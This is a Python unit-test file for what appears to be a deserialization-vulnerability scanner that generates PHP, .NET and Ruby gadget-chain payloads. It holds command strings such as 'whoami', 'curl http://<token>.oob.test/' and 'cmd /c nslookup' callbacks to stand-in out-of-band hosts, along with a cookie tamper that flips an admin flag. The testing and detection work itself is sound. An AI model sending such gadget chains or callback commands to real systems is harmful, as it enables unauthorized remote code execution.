    """Bug I (2026-11-21): PHP mutations re-encoded the latin-1 candidate with UTF-8, doubling every
    byte >= 0x80 (s:5:"José" -> 7 bytes) so unserialize() failed. End-to-end through
    normalize -> mutation -> replay rebuild, the server must get the original bytes with only
    the intended token changed."""

    def _server_bytes(self, php_bytes, probe="flip_boolean"):
        from Analyze.normalize import DataNormalizer
        from Replay.replay_request import ReplayRequest
        cookie = base64.b64encode(php_bytes).decode()
        norm = DataNormalizer(cookie)
        cand = norm.normalize()[0]
        vec = {"value": cand, "location": "cookie", "name": "session", "url": "http://x/", "method": "GET"}
        with patch("Analyze.payloadMutation.get_oob_domain", return_value=""):
            muts = PayloadMutation({"suggested_probe": probe, "exploit_type": "x"}, vec).mutate()
        m = [x for x in muts if x.get("type") == probe][0]
        m.update({"slot_value": cookie, "transform_chain": norm.get_transform_chain(cand),
                  "encoding_chain": norm.get_encoding_chain(cand)})
        return base64.b64decode(ReplayRequest()._select_payload_value(m))

    def test_non_ascii_utf8_value_survives_flip_boolean(self):
        php = 'O:4:"User":2:{s:8:"username";s:5:"José";s:5:"admin";b:0;}'.encode("utf-8")
        self.assertEqual(self._server_bytes(php), php.replace(b"b:0;", b"b:1;"))

    def test_vietnamese_value_survives_flip_boolean(self):
        name = "Nguyễn".encode("utf-8")
        php = b'O:4:"User":2:{s:8:"username";s:' + str(len(name)).encode() + b':"' + name + b'";s:5:"admin";b:0;}'
        self.assertEqual(self._server_bytes(php), php.replace(b"b:0;", b"b:1;"))

    def test_php_bytes_falls_back_to_utf8_for_real_text(self):
        self.assertEqual(PayloadMutation._php_bytes('s:6:"ẻ";'), 's:6:"ẻ";'.encode("utf-8"))
        self.assertEqual(PayloadMutation._php_bytes("Jos\xc3\xa9"), b"Jos\xc3\xa9")


class TestPhpggcCache(unittest.TestCase):
    """2026-11-30: _run_phpggc memoizes across PayloadMutation instances (one per vector).
    2026-12-01: "RCE: Command" chains (Symfony/RCE1) are built as `phpggc <chain> <command>`.
    phpggc is faked like the real one: `-i` reports the chain type; Symfony/RCE1 ("RCE: Command")
    accepts only <command>, Monolog/Laravel ("RCE: Function Call") only <function> <command>, and a
    wrong argument count is refused with rc=1 ('Invalid arguments'). A good call echoes
    chain|function|command as the payload (function "None" for the command form)."""

    TYPES = {"Symfony/RCE1": "RCE: Command", "Monolog/RCE1": "RCE: Function Call",
             "Laravel/RCE1": "RCE: Function Call", "Fake/CODE1": "RCE: PHP Code"}

    def setUp(self):
        PayloadMutation.clear_phpggc_cache()
        self.calls = []        # payload generations
        self.info_calls = []   # `phpggc -i <chain>` lookups

    def tearDown(self):
        PayloadMutation.clear_phpggc_cache()

    def fake_run(self, cmd, **kw):
        import subprocess
        if cmd[2] == "-i":
            self.info_calls.append(cmd[3])
            return subprocess.CompletedProcess(cmd, 0, stdout=f"Name           : {cmd[3]}\nType           : {self.TYPES[cmd[3]]}\n".encode(), stderr=b"")
        args = cmd[2:-1]                       # strip "php", path and the trailing "-b"
        chain = args[0]
        fn, command = (args[1], args[2]) if len(args) == 3 else ("None", args[1])
        self.calls.append((chain, fn, command))
        wants = 2 if self.TYPES[chain] == "RCE: Command" else 3 if self.TYPES[chain] == "RCE: Function Call" else 0
        if len(args) != wants:
            return subprocess.CompletedProcess(cmd, 1, stdout=f"Name : {chain}\nERROR: Invalid arguments".encode(), stderr=b"")
        out = base64.b64encode(f"{chain}|{fn}|{command}".encode())
        return subprocess.CompletedProcess(cmd, 0, stdout=out + b"\n", stderr=b"")

    def scan(self, token, url, location, name="ref_tag"):
        vec = {"value": 'O:3:"Tag":1:{s:4:"name";s:7:"organic";}', "location": location,
               "name": name, "url": url, "method": "GET"}
        with patch("Analyze.payloadMutation.subprocess.run", side_effect=self.fake_run), \
             patch("Analyze.payloadMutation.os.path.exists", return_value=True), \
             patch("Analyze.payloadMutation.get_oob_domain", return_value=f"{token}.oob.test"):
            return PayloadMutation({"suggested_probe": "gadget_chain", "exploit_type": "x"}, vec).mutate()

    def test_second_vector_reuses_inband_and_chain_forms(self):
        self.scan("aaaaaaaaaaaa", "http://t/api/cart", "cookie")
        self.assertEqual(sorted(self.info_calls), ["Laravel/RCE1", "Monolog/RCE1", "Symfony/RCE1"])
        self.assertEqual(len(self.calls), 16, "1st vector: in-band 4+4+1 (Symfony = command form) + OOB 3+3+1")
        self.calls.clear(); self.info_calls.clear()
        self.scan("bbbbbbbbbbbb", "http://t/api/profile", "cookie")
        self.assertEqual(self.info_calls, [], "chain forms are cached per process")
        self.assertEqual(len(self.calls), 7, "2nd vector: only the token-specific OOB payloads are generated")
        self.assertTrue(all("bbbbbbbbbbbb" in c for _, _, c in self.calls))

    def test_command_form_chain_built_with_command_only(self):
        out = self.scan("aaaaaaaaaaaa", "http://t/api/cart", "cookie")
        sym = [(m["type"], m["function"], m["command"]) for m in out if m.get("chain") == "Symfony/RCE1"]
        self.assertEqual(sym, [("php_object", None, "whoami"),
                               ("php_object_oob", None, "curl http://aaaaaaaaaaaa.oob.test/")])
        self.assertNotIn(("Symfony/RCE1", "system", "whoami"), self.calls, "never the 3-arg form any more")

    def test_rejection_still_cached_for_unsupported_chain_type(self):
        import subprocess
        pm = PayloadMutation({"suggested_probe": "gadget_chain"}, {"value": "x"})
        with patch("Analyze.payloadMutation.subprocess.run", side_effect=self.fake_run):
            self.assertIsNone(pm._run_phpggc("Fake/CODE1", "system", "whoami"))
            self.assertIsNone(pm._run_phpggc("Fake/CODE1", "system", "curl http://x.oob.test/"))
        self.assertEqual(len(self.calls), 1, "an 'RCE: PHP Code' chain is refused once, then skipped")

    def test_failed_type_lookup_falls_back_and_is_not_cached(self):
        pm = PayloadMutation({"suggested_probe": "gadget_chain"}, {"value": "x"})
        with patch("Analyze.payloadMutation.subprocess.run", side_effect=FileNotFoundError("php")):
            self.assertEqual(pm._phpggc_arg_form("Symfony/RCE1"), "function")
        self.assertEqual(PayloadMutation._PHPGGC_FORM, {})

    def test_cached_output_identical_to_uncached(self):
        self.scan("aaaaaaaaaaaa", "http://t/a", "cookie")
        cached = self.scan("bbbbbbbbbbbb", "http://t/b", "cookie")
        PayloadMutation.clear_phpggc_cache()
        fresh = self.scan("bbbbbbbbbbbb", "http://t/b", "cookie")
        self.assertEqual(cached, fresh)

    def test_cache_holds_only_payload_string_not_vector_fields(self):
        a = self.scan("aaaaaaaaaaaa", "http://t/api/cart", "cookie", "ref_tag")
        b = self.scan("bbbbbbbbbbbb", "http://t/api/login", "form_body", "tag")
        pa = {(m["chain"], m["payload"]) for m in a if m["type"] == "php_object"}
        pb = {(m["chain"], m["payload"]) for m in b if m["type"] == "php_object"}
        self.assertEqual(pa, pb, "same gadget strings reused")
        for m in b:
            self.assertEqual((m["url"], m["location"], m["name"]), ("http://t/api/login", "form_body", "tag"))

    def test_php_payloads_record_sink_function(self):
        """2026-12-01: the report header shows system("whoami") — each phpggc payload must carry the
        function it was built with, and it must match what phpggc was actually called with."""
        out = self.scan("aaaaaaaaaaaa", "http://t/api/cart", "cookie")
        inband = [m for m in out if m.get("type") == "php_object"]
        oob = [m for m in out if m.get("type") == "php_object_oob"]
        self.assertEqual({m["function"] for m in inband}, set(PayloadMutation.PHP_TYPE) | {None})
        self.assertEqual({m["function"] for m in oob}, set(PayloadMutation.PHP_OOB_TYPES) | {None})
        for m in inband + oob:   # the fake phpggc echoes chain|function|command in the payload
            self.assertEqual(base64.b64decode(m["payload"]).decode(), f'{m["chain"]}|{m["function"]}|{m["command"]}')

    def test_timeout_and_missing_php_are_not_cached(self):
        import subprocess
        pm = PayloadMutation({"suggested_probe": "gadget_chain"}, {"value": "x"})
        for exc in (subprocess.TimeoutExpired(["php"], 15), FileNotFoundError("php")):
            PayloadMutation.clear_phpggc_cache()
            with patch("Analyze.payloadMutation.subprocess.run", side_effect=exc) as run:
                self.assertIsNone(pm._run_phpggc("Monolog/RCE1", "system", "whoami"))
                self.assertIsNone(pm._run_phpggc("Monolog/RCE1", "system", "whoami"))
                self.assertEqual(run.call_count, 2, f"{type(exc).__name__} must be retried, not cached")
            self.assertEqual(PayloadMutation._PHPGGC_REJECTED, set())


class TestSingleLocalTestCommand(unittest.TestCase):
    """2026-11-30: one local test command (whoami) for every language — the oracle never reads
    command output, so id/hostname only tripled requests; `id` doesn't exist on Windows."""

    def test_only_whoami(self):
        self.assertEqual(PayloadMutation.TEST_COMMANDS, ["whoami"])
        self.assertIs(PayloadMutation.PHP_TEST_COMMANDS, PayloadMutation.TEST_COMMANDS)

    def test_no_id_or_hostname_in_local_rce_payloads(self):
        with patch("Analyze.payloadMutation.get_oob_domain", return_value=""):
            for probe, etype, want in (("node_serialize", "node-serialize RCE", "node_serialize_rce"),
                                       ("jsonpickle_exec", "jsonpickle", "jsonpickle_rce")):
                cmds = [r.get("command") for r in mutate('{"x":"_$$ND_FUNC$$_function(){return 1;}"}'
                                                         if probe == "node_serialize" else '{"py/object":"x"}',
                                                         probe, etype) if r.get("type") == want]
                self.assertEqual(cmds, ["whoami"], probe)


class TestDotnetJsonnetOobOnlyForJsonNetSinks(unittest.TestCase):
    """Bug G (2026-11-21): the hand-built Json.NET $type OOB canary was appended to EVERY .NET probe,
    so the BinaryFormatter sink /api/import-bin received JSON text ('7B-22-24-74…' parse error 500).
    It must only be emitted when the resolved formatter is Json.Net."""

    def _mutate_with_oob(self, probe, etype):
        with patch("Analyze.payloadMutation.get_oob_domain", return_value="tok.oob.test"), \
             patch("Analyze.payloadMutation.os.path.exists", return_value=False):
            return PayloadMutation({"suggested_probe": probe, "exploit_type": etype},
                                   {"value": "x", "location": "raw_body", "name": "payload"})._mutate_dotnet_oob()

    def test_binaryformatter_sink_gets_no_jsonnet_canary(self):
        out = self._mutate_with_oob("dotnet_deser", "BinaryFormatter RCE")
        self.assertFalse(any(r.get("type") == "dotnet_jsonnet_oob" for r in out))

    def test_jsonnet_sink_still_gets_jsonnet_canary(self):
        # One canary per callback command (curl + nslookup since 2026-11-24, DNS-name domain).
        out = self._mutate_with_oob("jsonnet", "JSON.NET TypeNameHandling RCE")
        self.assertEqual(sum(r.get("type") == "dotnet_jsonnet_oob" for r in out), 2)


class TestDotnetOobNslookupVariant(unittest.TestCase):
    """Legacy .NET Framework hosts (Server 2012/2016, Win7) have no curl.exe, so `cmd /c curl`
    dies before any DNS lookup and the OOB canary never reaches the collector. nslookup exists on
    every Windows version; the DNS query for <token>.<domain> is itself the confirmation.
    Mirrors Java's RCE_ESCALATION_OOB_COMMANDS (nslookup + curl)."""

    def _jsonnet_canaries(self, domain):
        with patch("Analyze.payloadMutation.get_oob_domain", return_value=domain), \
             patch("Analyze.payloadMutation.os.path.exists", return_value=False):
            out = PayloadMutation({"suggested_probe": "jsonnet", "exploit_type": "JSON.NET TypeNameHandling RCE"},
                                  {"value": "x", "location": "raw_body", "name": "payload"})._mutate_dotnet_oob()
        return decoded_payloads([r for r in out if r.get("type") == "dotnet_jsonnet_oob"])

    def test_dns_domain_gets_curl_and_nslookup_canaries(self):
        raws = self._jsonnet_canaries("tok123.oob.test")
        self.assertEqual(len(raws), 2)
        self.assertTrue(any('"/c curl http://tok123.oob.test/"' in r for r in raws), raws)
        self.assertTrue(any('"/c nslookup tok123.oob.test"' in r for r in raws), raws)

    def test_command_field_matches_what_the_canary_runs(self):
        # 2026-12-02: the nslookup canary reported command="http://tok…/" (the URL), so the
        # report/extension showed "fetch http://…" for a payload that runs `nslookup tok…`.
        with patch("Analyze.payloadMutation.get_oob_domain", return_value="tok123.oob.test"), \
             patch("Analyze.payloadMutation.os.path.exists", return_value=False):
            out = PayloadMutation({"suggested_probe": "jsonnet", "exploit_type": "JSON.NET TypeNameHandling RCE"},
                                  {"value": "x", "location": "raw_body", "name": "payload"})._mutate_dotnet_oob()
        canaries = [r for r in out if r.get("type") == "dotnet_jsonnet_oob"]
        by_chain = {r["chain"]: r for r in canaries}
        self.assertEqual(by_chain["ObjectDataProvider: dns callback"]["command"], "nslookup tok123.oob.test")
        self.assertEqual(by_chain["ObjectDataProvider: http callback"]["command"], "curl http://tok123.oob.test/")
        for r in canaries:
            self.assertIn(f'"/c {r["command"]}"', base64.b64decode(r["payload"]).decode())

    def test_path_form_domain_skips_nslookup(self):
        # Token lives in the URL path (host:port/<token>) — a DNS lookup could never carry it.
        for domain in ("127.0.0.1:9000/tok", "oob.test.local/tok", "127.0.0.1"):
            raws = self._jsonnet_canaries(domain)
            self.assertEqual(len(raws), 1, domain)
            self.assertIn("/c curl ", raws[0])
            self.assertNotIn("nslookup", raws[0])

    def test_ysonet_branch_runs_every_gadget_with_both_commands(self):
        seen = []

        def fake_ysonet(self_, formatter, gadget, command):
            seen.append((formatter, gadget, command))
            return base64.b64encode(b"stub").decode()

        with patch("Analyze.payloadMutation.get_oob_domain", return_value="tok9.oob.test"), \
             patch("Analyze.payloadMutation.os.path.exists", return_value=True), \
             patch.object(PayloadMutation, "_run_ysonet", fake_ysonet):
            out = PayloadMutation({"suggested_probe": "dotnet_deser", "exploit_type": "BinaryFormatter RCE"},
                                  {"value": "x", "location": "raw_body", "name": "payload"})._mutate_dotnet_oob()
        for gadget in PayloadMutation.DOTNET_OOB_EXEC_GADGETS:
            self.assertIn(("BinaryFormatter", gadget, "curl http://tok9.oob.test/"), seen)
            self.assertIn(("BinaryFormatter", gadget, "nslookup tok9.oob.test"), seen)
        # bug K (fixed 2026-12-01): ActivitySurrogateSelector ignores -c, so it is not an OOB canary
        self.assertFalse(any(g == "ActivitySurrogateSelector" for _, g, _ in seen))
        self.assertIn("ActivitySurrogateSelector", PayloadMutation.DOTNET_GADGETS, "still used in-band")
        labels = [r.get("chain") or "" for r in out if r.get("type") == "dotnet_ysonet_oob"]
        self.assertTrue(any(l.endswith("dns callback") for l in labels), labels)
        self.assertTrue(any(l.endswith("http callback") for l in labels), labels)


class TestDotnetLookupOobCanaries(unittest.TestCase):
    """2026-12-01: lookup-only .NET canaries (the .NET counterpart of Java URLDNS) — ysonet
    ObjRef (tcp:// remoting URL) and WbemClassObjectUnmarshal (bare host), both verified on .NET
    Framework 4.8.1. No process is created on the target. FileSystemInfo was removed (no callout
    on 4.8.1; its SMB leg can leak NTLM credentials)."""

    def run_oob(self, oob, probe="dotnet_deser", etype="BinaryFormatter RCE", supported=None):
        seen = []

        def fake_ysonet(self_, formatter, gadget, command):
            seen.append((formatter, gadget, command))
            if supported is not None and gadget not in supported:
                return None          # ysonet refuses the formatter (rc 127)
            return base64.b64encode(b"stub").decode()

        with patch("Analyze.payloadMutation.get_oob_domain", return_value=oob), \
             patch("Analyze.payloadMutation.os.path.exists", return_value=True), \
             patch.object(PayloadMutation, "_run_ysonet", fake_ysonet):
            out = PayloadMutation({"suggested_probe": probe, "exploit_type": etype},
                                  {"value": "x", "location": "raw_body", "name": "payload"})._mutate_dotnet_oob()
        return seen, [m for m in out if m.get("type") == "dotnet_lookup_oob"]

    def test_each_gadget_gets_its_own_input_form(self):
        seen, out = self.run_oob("abc123def456.oob.test")
        self.assertEqual([(g, c) for _, g, c in seen if g in dict(PayloadMutation.DOTNET_LOOKUP_GADGETS)], [
            ("ObjRef", "tcp://abc123def456.oob.test:8080/oob"),
            ("WbemClassObjectUnmarshal", "abc123def456.oob.test")])
        self.assertEqual(len(out), 2)
        for m in out:
            self.assertIn("abc123def456.oob.test", m["command"])
            self.assertTrue(m["chain"].startswith("BinaryFormatter/") and m["chain"].endswith(": dns lookup"))

    def test_filesysteminfo_never_sent(self):
        """Removed 2026-12-01 (user): no callout on .NET Framework 4.8.1 + SMB/NTLM credential risk."""
        seen, _ = self.run_oob("abc123def456.oob.test")
        self.assertNotIn("FileSystemInfo", dict(PayloadMutation.DOTNET_LOOKUP_GADGETS))
        self.assertFalse(any(g == "FileSystemInfo" for _, g, _ in seen))
        self.assertFalse(any("\\\\" in c for _, _, c in seen), "no UNC path is ever sent")

    def test_formatter_refused_by_ysonet_is_skipped(self):
        # ysonet has no Json.Net support for ObjRef (rc 127) -> only Wbem remains for a $type sink
        _, out = self.run_oob("abc123def456.oob.test", probe="jsonnet", etype="JSON.NET TypeNameHandling RCE",
                              supported={"WbemClassObjectUnmarshal"})
        self.assertEqual([m["chain"] for m in out], ["Json.Net/WbemClassObjectUnmarshal: dns lookup"])

    def test_path_form_oob_address_skips_lookup_canaries(self):
        seen, out = self.run_oob("host.docker.internal:9000/abc123def456")
        self.assertEqual(out, [])
        self.assertFalse(any(g in dict(PayloadMutation.DOTNET_LOOKUP_GADGETS) for _, g, _ in seen))

    def test_registered_as_lookup_canary(self):
        from Replay.oob_confirm import oob_kind
        self.assertEqual(oob_kind("dotnet_lookup_oob"), "lookup")


class TestRubyDetectionCallbackChain(unittest.TestCase):
    """Ruby Oj/YAML detection (callback) gadget chain — Gem::Requirement -> RemoteFetcher
    (s3) OOB variant, emitted ALONGSIDE the in-band object-injection payload. This is the
    only path that lets a Ruby sink reach oob_confirmed. Re-implemented from GitHub Security
    Lab ruby-unsafe-deserialization (MIT), detection-only (no RCE)."""

    @patch("Analyze.payloadMutation.get_oob_domain", return_value="tok9.oast.fun")
    def test_oj_adds_detection_chain_with_token(self, _m):
        import json
        results = mutate('{"^o":"Object"}', "oj_object", "Oj Object Deserialization")
        det = [r for r in results if r.get("type") == "oj_detection_oob"]
        self.assertEqual(len(det), 1, "Oj sink must emit exactly one detection-chain OOB payload")
        chain = json.loads(det[0]["payload_raw"])  # must be valid Oj object-mode JSON
        self.assertIn("tok9.oast.fun?", det[0]["payload_raw"], "callback host must carry the OOB token")
        self.assertIn("Gem::Requirement", det[0]["payload_raw"])

    @patch("Analyze.payloadMutation.get_oob_domain", return_value="tok9.oast.fun")
    def test_yaml_ruby_adds_detection_chain_with_token(self, _m):
        results = mutate("--- !ruby/object:OpenStruct", "yaml_exec", "YAML Ruby Object Injection")
        det = [r for r in results if r.get("type") == "yaml_detection_oob"]
        self.assertEqual(len(det), 1)
        self.assertIn('host: "tok9.oast.fun?"', det[0]["payload_raw"])
        self.assertIn("Gem::RequestSet::Lockfile", det[0]["payload_raw"])

    @patch("Analyze.payloadMutation.get_oob_domain", return_value="")
    def test_no_detection_chain_when_oob_absent_but_object_injection_stays(self, _m):
        oj = mutate('{"^o":"Object"}', "oj_object", "Oj Object Deserialization")
        yml = mutate("--- !ruby/object:OpenStruct", "yaml_exec", "YAML Ruby Object Injection")
        self.assertFalse(any(r.get("type") == "oj_detection_oob" for r in oj))
        self.assertFalse(any(r.get("type") == "yaml_detection_oob" for r in yml))
        # the in-band object-injection markers must remain (detection without OOB still works)
        self.assertTrue(any(r.get("type") == "oj_object" for r in oj))
        self.assertTrue(any(r.get("type") == "yaml_ruby_object" for r in yml))


class TestRubyMarshalDetectionChain(unittest.TestCase):
    """Ruby Marshal detection gadget chains generated by the UNMODIFIED vendored scripts of
    GitHubSecurityLab/ruby-unsafe-deserialization (tools/ruby, 2026-11-28): only the `url =`
    line of an in-memory copy is swapped, only the first hex line (detection chain) is used,
    and the plain Marshal object-injection payloads stay."""

    ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
    SCRIPTS = ("marshal/3.2.4/marshal-rce-ruby-3.2.4.rb", "marshal/3.4-rc/marshal-rce-ruby-3.4-rc.rb")
    DET = "0408" + "aa" * 40
    RCE = "0408" + "bb" * 40

    def fake_run(self, seen):
        import subprocess as sp

        def run(cmd, **kw):
            if cmd[:2] == ["ruby", "-ruri"]:                 # gadget script on stdin
                seen.append(kw["input"])
                # bug Q: must run from the filesystem root, never the tool dir (the 3.4-rc
                # script embeds cwd-derived paths into the payload)
                assert kw.get("cwd") == os.path.abspath(os.sep), kw.get("cwd")
                out = f"Detection gadget chain using callback URL x:\n{self.DET}\n{self.RCE}\n".encode()
                return sp.CompletedProcess(cmd, 0, out, b"")
            return sp.CompletedProcess(cmd, 0, "BAhvOgtPYmplY3QA\n", "")   # plain `ruby -e` helper
        return run

    @patch("Analyze.payloadMutation.get_oob_domain", return_value="tok9.oob.test")
    def test_url_line_swapped_only_and_first_hex_line_used(self, _m):
        import re
        seen = []
        with patch("Analyze.payloadMutation.subprocess.run", side_effect=self.fake_run(seen)):
            results = mutate("BAhvOgtPYmplY3QA", "ruby_marshal", "Ruby Marshal Deserialization")
        det = [r for r in results if r.get("type") == "ruby_marshal_oob"]
        self.assertEqual(len(det), 2, "one payload per vendored script (3.2.4 + 3.4-rc)")
        for r in det:
            self.assertEqual(base64.b64decode(r["payload"]).hex(), self.DET, "must use the DETECTION line, not RCE")
            self.assertIn("tok9.oob.test/x.rz", r["command"])
        self.assertTrue(any(r.get("type") == "ruby_marshal" for r in results), "object-injection payloads stay")
        url_re = re.compile(rb'^url\s*=\s*"[^"]*"', re.M)
        for rel, script in zip(self.SCRIPTS, seen):
            with open(os.path.join(self.ROOT, "tools", "ruby", rel), "rb") as f:
                original = f.read()
            self.assertIn(b'url = "tok9.oob.test/x.rz"', script)
            self.assertEqual(url_re.sub(b"", script, count=1), url_re.sub(b"", original, count=1),
                             "only the url line may differ from the vendored script")

    @patch("Analyze.payloadMutation.get_oob_domain", return_value="")
    def test_nothing_when_oob_absent(self, _m):
        seen = []
        with patch("Analyze.payloadMutation.subprocess.run", side_effect=self.fake_run(seen)):
            results = mutate("BAhvOgtPYmplY3QA", "ruby_marshal")
        self.assertFalse(any(r.get("type") == "ruby_marshal_oob" for r in results))
        self.assertEqual(seen, [], "no gadget script may run without an OOB domain")

    @patch("Analyze.payloadMutation.get_tool_path", return_value="")
    @patch("Analyze.payloadMutation.get_oob_domain", return_value="tok9.oob.test")
    def test_disabled_when_tool_path_empty(self, *_m):
        self.assertEqual(PayloadMutation({"suggested_probe": "ruby_marshal"}, {"value": "x"})
                         ._mutate_ruby_marshal_oob(), [])

    @patch("Analyze.payloadMutation.get_oob_domain", return_value="tok9.oob.test")
    def test_missing_ruby_is_reported_not_raised(self, _m):
        with patch("Analyze.payloadMutation.subprocess.run", side_effect=FileNotFoundError("ruby")):
            out = PayloadMutation({"suggested_probe": "ruby_marshal"}, {"value": "x"})._mutate_ruby_marshal_oob()
        self.assertEqual(len(out), 2)
        self.assertTrue(all("ruby not found" in r["error"] for r in out))

    @patch("Analyze.payloadMutation.get_tool_path")
    @patch("Analyze.payloadMutation.get_oob_domain", return_value="tok9.oob.test")
    def test_missing_script_is_reported(self, _m, tool_path):
        tool_path.return_value = os.path.join(self.ROOT, "no-such-dir")
        out = PayloadMutation({"suggested_probe": "ruby_marshal"}, {"value": "x"})._mutate_ruby_marshal_oob()
        self.assertEqual(len(out), 2)
        self.assertTrue(all("not found" in r["error"] for r in out))

    def test_vendored_files_match_upstream_hashes(self):
        import hashlib
        expected = {
            "marshal/3.2.4/marshal-rce-ruby-3.2.4.rb": "3481209b024826a58f9e3024e5898b9f7b6a1aeecc2067ed34599552521fc7ab",
            "marshal/3.4-rc/marshal-rce-ruby-3.4-rc.rb": "f188819e84367f1c28b98d45870cd204c7661d740e7fc852a469c2b37734ed86",
            "LICENSE": "16192ff055e417c82e5edc2d32b811e7d11d9150b237b4332e38e43934a95a26",
        }
        for rel, sha in expected.items():
            with open(os.path.join(self.ROOT, "tools", "ruby", rel), "rb") as f:
                self.assertEqual(hashlib.sha256(f.read()).hexdigest(), sha, rel)

    @unittest.skipUnless(__import__("shutil").which("ruby"), "ruby not on PATH")
    @patch("Analyze.payloadMutation.get_oob_domain", return_value="tok9.oob.test")
    def test_real_generation_with_local_ruby(self, _m):
        out = PayloadMutation({"suggested_probe": "ruby_marshal"}, {"value": "x"})._mutate_ruby_marshal_oob()
        self.assertEqual([r.get("type") for r in out], ["ruby_marshal_oob"] * 2, out)
        for r in out:
            raw = base64.b64decode(r["payload"])
            self.assertEqual(raw[:2], b"\x04\x08", "Marshal 4.8 stream")
            self.assertIn(b"tok9.oob.test/x.rz", raw)
            self.assertIn(b"Gem::RequestSet::Lockfile", raw)
            # bug Q: no path of the scanner machine may travel to the target
            self.assertNotIn(self.ROOT.encode(), raw)
            self.assertNotIn(os.getcwd().encode(), raw)
            self.assertNotIn(b"Thesis", raw)


if __name__ == "__main__":
    unittest.main(verbosity=2)
